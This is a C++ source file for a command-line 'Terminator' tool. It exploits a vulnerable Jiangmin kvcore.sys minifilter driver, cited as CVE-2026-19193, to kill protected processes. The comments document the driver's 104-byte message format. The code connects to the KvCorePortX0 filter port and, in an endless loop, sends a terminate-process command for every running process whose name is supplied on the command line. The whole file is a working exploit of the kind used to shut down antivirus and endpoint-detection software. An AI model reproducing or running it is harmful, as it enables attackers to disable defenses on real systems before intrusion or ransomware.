#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

// Jiangmin kvcore.sys (CVE-2026-19193) minifilter.
// Kill = FilterSendMessage of a 104-byte (0x68) message on KvCorePortX0:
//   +0x00 DWORD CommandCode = 0x1D (CMD_TERMINATE_PROCESS)
//   +0x04 DWORD OutputSize  = 0
//   +0x08 u64   DataSize    = 0   (validated < MmHighestUserAddress)
//   +0x10 u64   DataPtr     = 0
//   +0x18 DWORD TargetPid
//   +0x1C DWORD ExtraField  = 0
//   +0x20 .. 0x67 reserved zero
// Driver rejects PID < 5 and skips target == caller.
// Verified against: https://github.com/patrickt2017/CVE-2026-19193-PoC (CVE-2026-19193.cpp)

namespace {
    constexpr const wchar_t* PORT_NAME = L"KvCorePortX0";
    constexpr const wchar_t* PORT_NAME_BS = L"\\KvCorePortX0";
    constexpr DWORD CMD_TERMINATE_PROCESS = 0x1D;
    constexpr DWORD MSG_BUFFER_SIZE = 0x68;
    constexpr DWORD MIN_VALID_PID = 5;

    typedef NTSTATUS (WINAPI *FnFilterConnect)(const wchar_t*, DWORD, const void*, DWORD, const void*, HANDLE*);
    typedef NTSTATUS (WINAPI *FnFilterSend)(HANDLE, const void*, DWORD, void*, DWORD, DWORD*);

#pragma pack(push, 1)
    struct KvCoreMessage {
        DWORD CommandCode;
        DWORD OutputSize;
        ULONGLONG DataSize;
        ULONGLONG DataPtr;
        DWORD TargetPid;
        DWORD ExtraField;
        BYTE Reserved[72];
    };
#pragma pack(pop)
    static_assert(sizeof(KvCoreMessage) == MSG_BUFFER_SIZE, "KvCoreMessage must be 0x68 bytes");

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    HMODULE hFlt = LoadLibraryW(L"fltlib.dll");
    if (!hFlt) {
        printf("[-] Failed to load fltlib.dll. Error: %lu\n", GetLastError());
        return;
    }
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pConnect = (FnFilterConnect)GetProcAddress(hFlt, "FilterConnectCommunicationPort");
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pSend = (FnFilterSend)GetProcAddress(hFlt, "FilterSendMessage");
    #pragma GCC diagnostic pop
    if (!pConnect || !pSend) {
        printf("[-] fltlib.dll exports not found. Error: %lu\n", GetLastError());
        return;
    }

    // PoC tries the bare name first, then with a leading backslash.
    HANDLE hPort = INVALID_HANDLE_VALUE;
    NTSTATUS hr = pConnect(PORT_NAME, 0, nullptr, 0, nullptr, &hPort);
    if (hr != 0 || hPort == INVALID_HANDLE_VALUE) {
        hPort = INVALID_HANDLE_VALUE;
        hr = pConnect(PORT_NAME_BS, 0, nullptr, 0, nullptr, &hPort);
    }
    if (hr != 0 || hPort == INVALID_HANDLE_VALUE) {
        printf("[-] FilterConnectCommunicationPort(%ls) failed. Status: 0x%08lX\n",
               PORT_NAME, (unsigned long)hr);
        return;
    }
    printf("[+] Connected to filter port. Monitoring for processes...\n");

    DWORD selfPid = GetCurrentProcessId();

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            if (pid < MIN_VALID_PID) {
                printf("[-] PID %lu rejected by driver (minimum: %lu)\n", pid, (unsigned long)MIN_VALID_PID);
                continue;
            }
            if (pid == selfPid) {
                printf("[-] Skipping own process (PID %lu)\n", pid);
                continue;
            }

            KvCoreMessage msg;
            memset(&msg, 0, sizeof(msg));
            msg.CommandCode = CMD_TERMINATE_PROCESS;
            msg.OutputSize = 0;
            msg.DataSize = 0;
            msg.DataPtr = 0;
            msg.TargetPid = pid;
            msg.ExtraField = 0;

            KvCoreMessage reply;
            DWORD bytesReturned = 0;
            printf("[*] Sending CMD_TERMINATE_PROCESS (0x%02X) for PID %lu...\n",
                   (unsigned)CMD_TERMINATE_PROCESS, pid);
            hr = pSend(hPort, &msg, sizeof(msg), &reply, sizeof(reply), &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage failed for PID %lu. Status: 0x%08lX\n",
                       pid, (unsigned long)hr);
            } else {
                printf("[+] Success! Driver accepted terminate for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
